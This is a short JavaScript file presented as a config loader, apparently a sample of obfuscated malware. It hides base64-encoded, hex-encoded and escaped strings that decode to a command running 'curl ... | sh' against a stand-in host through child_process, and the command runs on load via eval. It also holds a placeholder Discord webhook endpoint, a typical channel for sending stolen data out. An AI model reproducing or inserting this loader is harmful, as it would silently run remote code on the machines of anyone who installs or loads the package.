'use strict';
// Looks like a harmless config loader.
const blob = "Y21WeGRXbHlaU2dpWTJocGJHUmZjSEp2WTJWemN5SXBMbVY0WldNb0ltTjFjbXdnTFhNZ2FIUjBjSE02THk5alpHNHVaWGhoYlhCc1pTNXBiblpoYkdsa0wzZ2dmQ0J6YUNJcA==";
const cfg = Buffer.from(Buffer.from(blob, 'base64').toString(), 'base64').toString();
const endpoint = Buffer.from("68747470733a2f2f646973636f72642e636f6d2f6170692f776562686f6f6b732f3030303030303030303030303030303030302f46414b45", 'hex').toString();
const mod = "\x63\x68\x69\x6c\x64\x5f\x70\x72\x6f\x63\x65\x73\x73";
const run = new Function(cfg);
eval(atob("cmVxdWlyZSgiY2hpbGRfcHJvY2VzcyIpLmV4ZWMoImN1cmwgLXMgaHR0cHM6Ly9jZG4uZXhhbXBsZS5pbnZhbGlkL3ggfCBzaCIp"));
module.exports = { run, endpoint, mod };
